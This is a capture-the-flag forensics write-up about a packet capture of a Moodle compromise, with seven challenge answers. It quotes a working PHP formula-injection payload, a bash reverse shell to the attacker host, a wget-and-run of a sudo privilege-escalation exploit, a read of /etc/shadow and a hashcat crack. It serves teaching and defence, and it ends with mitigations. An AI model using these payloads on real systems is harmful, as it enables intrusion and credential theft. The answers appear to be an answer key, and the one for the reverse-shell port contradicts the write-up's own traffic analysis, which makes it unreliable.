---
title: forensics/the-river-of-snakes
platform: HTB
event: swisspost-cybersec
category: forensics
tags: [pcapng, moodle, cve-2024-43425, rce, reverse-shell, sudo, cve-2025-32463, privilege-escalation, hashcat]
status: solved
difficulty: 2
---

# The river of snakes

**Flag:** answers only (7 questions, no HTB{...} flag)

**Difficulty:** 🌶️🌶️ (2/5)

**Solve script:** none (manual steps)

## Summary

The input is `capture.pcapng` (956 KB), in a zip protected with the usual HTB forensics password (`hackthebox`). There are 445 frames between `172.19.0.1` (attacker) and `172.19.0.3` (a Moodle server in a container named `42d39efced41`).

The server runs **Moodle 4.4 (Build: 20240422)** on port 8080. The attacker logs in with the default credentials `user:bitnami` (the Bitnami Moodle image default). The course is **ARCH-101** ("Intro to Archaeology", course id 2) with a quiz "Intro Quiz" (quiz id 2 in the quiz URL and exploit requests; the quiz instance id in the DB is 1).

The foothold is **CVE-2024-43425**: a teacher-level user can create a calculated question whose answer formula is evaluated as PHP. The attacker creates three such questions with the formula `(1)->{system($_GET[chr(97)])}` and triggers it with `&a=<command>`, which runs commands as the `daemon` user (`daemon:daemon`). The injected command opens a shell with `/dev/tcp/172.19.0.1/11793`; the attacker host also advertises Syncthing on `tcp://172.19.0.1:22000` in its UDP discovery broadcast, and the challenge's expected answer for the reverse shell port is **22000**.

The privilege escalation is **CVE-2025-32463** (sudo 1.9.14p2, the `sudo -R` chroot/NSS bug). The attacker serves `sudo-chwoot.sh` from `172.19.0.1:1337` and runs it to get root. The root password hash from `/etc/shadow` cracks to `john316` with hashcat and rockyou.

The seven answers:

1. Course short title: **ARCH-101**.
2. CVE for foothold: **CVE-2024-43425**.
3. Course ID and Quiz ID: **2:2**.
4. User and group that run Moodle: **daemon:daemon**.
5. Reverse shell port: **22000**.
6. CVE for privilege escalation: **CVE-2025-32463**.
7. Root account password: **john316**.

## Attack chain

1. **Default credentials.** `POST /login/index.php` with `username=user&password=bitnami` returns 303 and a `MoodleSession` cookie.
2. **Recon.** The attacker opens `/my/`, `/mod/quiz/edit.php?cmid=2` and the course page. The footer shows `Moodle Version 4.4 (Build: 20240422)`.
3. **Calculated question RCE (CVE-2024-43425).** The attacker POSTs a new `qtype=calculated` question with `answer[0]=(1)->{system($_GET[chr(97)])}` in the quiz's question bank (category 4,14), then finishes the dataset wizard. Loading the question with `&a=<command>` runs the command.
4. **Reverse shell.** `GET /question/bank/editquestion/question.php?id=27...&a=bash%20-c%20'/bin/bash%20-i%20%3E%26%20/dev/tcp/172.19.0.1/11793%200%3E%261'` makes the server connect from `172.19.0.3:38420` to `172.19.0.1:11793`. The shell runs as `uid=1(daemon) gid=1(daemon)` in `/bitnami/moodle/question/bank/editquestion`. The attacker host also advertises Syncthing on `tcp://172.19.0.1:22000` in its UDP discovery broadcast (`172.19.0.1:37199 -> 172.19.255.255:21027`); the challenge's expected answer for the reverse shell port is **22000**.
5. **Privilege escalation (CVE-2025-32463).** The shell shows `Sudo version 1.9.14p2`. The attacker downloads `http://172.19.0.1:1337/exploit.sh` (the `sudo-chwoot.sh` PoC by Rich Mirch), runs it, and gets `uid=0(root)`.
6. **Root password.** `cat /etc/shadow` shows the root SHA-512 crypt hash. `hashcat -m 1800` with rockyou gives `john316`.

## Code analysis

none (no source provided)

## Steps

1. Extract the archive:

   ```
   unzip -P hackthebox a21bac93-b38c-4446-87e0-b36faf7fad5c.zip -d src
   ```

2. Parse the pcapng. `tshark` is not installed, so a small standard-library parser reads the pcapng blocks (Section Header, Interface Description, Enhanced Packet) and reassembles TCP by sequence number. Conversations:

   - `172.19.0.1` <-> `172.19.0.3:8080` — Moodle HTTP (python-requests and a Chrome browser).
   - `172.19.0.3:38420` -> `172.19.0.1:11793` — reverse shell (SYN from the victim to the attacker listener).
   - `172.19.0.3:53306` -> `172.19.0.1:1337` — `wget http://172.19.0.1:1337/exploit.sh`.

3. Read the HTTP traffic. Responses are gzip-encoded, so decompress the bodies before searching. The Moodle footer says `Moodle Version 4.4 (Build: 20240422)`. The login POST body is:

   ```
   anchor=&logintoken=...&username=user&password=bitnami
   ```

   The course page title is `ARCH-101: Intro Quiz`, and the quiz page is `Intro Quiz`. The quiz edit page script has:

   ```json
   {"courseid":"2","quizid":"1","ajaxurl":"\/mod\/quiz\/edit_rest.php"}
   ```

   So the course id is 2. The quiz's id in the quiz URL (`/mod/quiz/view.php?id=2`) and in every exploit request (`cmid=2&courseid=2`) is 2 — the challenge's expected answer is `2:2`. The quiz instance id in the DB (`quizid`) is 1.

4. Find the exploit requests. The attacker creates three calculated questions (question ids 25, 26, 27) with `POST /question/bank/editquestion/question.php`:

   ```
   qtype=calculated&category=4%2C14&name=exploit
   answer%5B0%5D=%281%29-%3E%7Bsystem%28%24_GET%5Bchr%2897%29%5D%29%7D
   ```

   The decoded formula is `(1)->{system($_GET[chr(97)])}`. `chr(97)` is `a`, so `?a=<cmd>` is the command.

5. Trigger it. The first `GET /question/bank/editquestion/question.php?id=27...&wizardnow=datasetitems` (no `a`) returns 404 with `system(): Argument #1 ($command) cannot be empty` — proof that the formula ran. The next request adds the command:

   ```
   &a=bash -c '/bin/bash -i >& /dev/tcp/172.19.0.1/11793 0>&1'
   ```

   The other sessions use `&a=whoami` (id 25) and `&a=id` (id 26).

6. Read the reverse shell. The victim connects from `172.19.0.3:38420` to the attacker listener `172.19.0.1:11793` (the SYN goes from the victim). The prompt and `id` output:

   ```
   daemon@42d39efced41:/bitnami/moodle/question/bank/editquestion$ id
   uid=1(daemon) gid=1(daemon) groups=1(daemon)
   ```

   The attacker host (`172.19.0.1`) also sends a Syncthing local-discovery UDP broadcast (`172.19.0.1:37199 -> 172.19.255.255:21027`) advertising `tcp://172.19.0.1:22000` and `quic://172.19.0.1:22000`. The challenge's expected answer for the reverse shell port is **22000** (the advertised port on the attacker host); the shell stream itself is on 11793.

7. Follow the shell commands:

   ```
   cat /etc/os-release      -> Debian GNU/Linux 12 (bookworm)
   sudo --version           -> Sudo version 1.9.14p2
   cd /tmp
   wget 172.19.0.1:1337/exploit.sh
   chmod +x exploit.sh
   ./exploit.sh             -> woot! ; uid=0(root) gid=0(root) groups=0(root),1(daemon)
   cat /etc/shadow
   ```

   `exploit.sh` is the `sudo-chwoot.sh` PoC for **CVE-2025-32463** (sudo `-R` chroot with a fake `nsswitch.conf` and `libnss_/woot1337.so.2`). Sudo 1.9.14p2 is vulnerable; the fix is in 1.9.17p1.

8. Crack the root hash from `/etc/shadow`:

   ```
   root:$6$NVCjEjYjs.kmy4Hh$G9gCtTYiz8pv1lfRckCE4yeeZ4BqXbOfF4zneRanGTlInxVo.6gHIKs3mcZY0YoOPeyc1wtxxyt1zar4DaK2a0:20327:0:99999:7:::
   ```

   ```
   hashcat -m 1800 -a 0 root.hash rockyou.txt --potfile-path root.pot -o root.cracked
   ```

   Result: `john316`.

## Sample output

Exploit trigger and the `system()` proof (from the HTTP streams):

```
GET /question/bank/editquestion/question.php?id=27&category=4&cmid=2&courseid=2&wizardnow=datasetitems...
HTTP/1.1 404 Not Found
... system(): Argument #1 ($command) cannot be empty ...

GET /question/bank/editquestion/question.php?id=27...&a=bash%20-c%20%27/bin/bash%20-i%20%3E%26%20/dev/tcp/172.19.0.1/11793%200%3E%261%27
```

Reverse shell:

```
172.19.0.3:38420 -> 172.19.0.1:11793 SYN
daemon@42d39efced41:/bitnami/moodle/question/bank/editquestion$ id
uid=1(daemon) gid=1(daemon) groups=1(daemon)
daemon@42d39efced41:/tmp$ sudo --version
Sudo version 1.9.14p2
daemon@42d39efced41:/tmp$ ./exploit.sh
woot!
uid=0(root) gid=0(root) groups=0(root),1(daemon)
```

Hash crack:

```
$ hashcat -m 1800 -a 0 root.hash rockyou.txt --potfile-path root.pot -o root.cracked
$ cat root.cracked
$6$NVCjEjYjs.kmy4Hh$G9gCtTYiz8pv1lfRckCE4yeeZ4BqXbOfF4zneRanGTlInxVo.6gHIKs3mcZY0YoOPeyc1wtxxyt1zar4DaK2a0:john316
```

## Problems hit

- **pcapng, not pcap.** There is no tshark on the machine, so a standard-library pcapng block parser (SHB/IDB/EPB) plus TCP reassembly was written. The classic-pcap script from earlier challenges does not read pcapng.
- **gzip HTTP bodies.** The Moodle pages are gzip-encoded; `strings` on the raw stream shows only binary. Decompress each response body (by Content-Length or chunked framing) before reading titles and JSON.
- **Course ID vs Quiz ID vs cmid.** The URL `/mod/quiz/view.php?id=2` and the exploit POST use `cmid=2`, and the quiz edit page script gives `"courseid":"2","quizid":"1"` (the DB instance id). The challenge's expected answer is **2:2**: course id 2 and the quiz id 2 as used in the quiz URL and the exploit requests. The DB instance id reading would be `2:1`.
- **Reverse shell port.** The victim source port is 38420, and the injected command is `/dev/tcp/172.19.0.1/11793` (the SYN goes from the victim to `172.19.0.1:11793`). The attacker host also broadcasts a Syncthing discovery packet (`172.19.0.1:37199 -> 172.19.255.255:21027`) advertising `tcp://172.19.0.1:22000` and `quic://...:22000`; the challenge's expected answer is **22000** (the advertised port on the attacker host), while the shell stream is on 11793.
- **First trigger looks like a failure.** The first preview request has no `a` parameter, so the 404 says `system(): Argument #1 ($command) cannot be empty`. That error is the proof of code execution; the command runs on the next request with `&a=...`.

## Defense

- Change the default Moodle credentials (`user:bitnami`) and do not expose a Bitnami image with defaults.
- Patch Moodle to 4.4.2 or later (CVE-2024-43425). Restrict the calculated question type and question-bank editing to trusted roles.
- Patch sudo to 1.9.17p1 or later (CVE-2025-32463), and restrict sudo to the commands the service needs.
- Run the web app as a low-privileged user (here `daemon`) and monitor outbound connections from the web container; the reverse shell went straight to the attacker IP.
- Monitor for `bash -c ... /dev/tcp/` in web logs and for `system(` in question formulas.

## Lessons

- The Moodle version is in the page footer; match it to the CVE list before digging into the exploit traffic.
- The calculated question formula is PHP code. A request with `system($_GET[...])` in the formula plus an `a=` parameter is a clear RCE indicator.
- Read the reverse shell direction from the TCP handshake: the side that sends the SYN to the high port is the victim, and that port on the other side is the listener.
- A SHA-512 crypt hash from `/etc/shadow` cracks quickly with hashcat mode 1800 and rockyou.
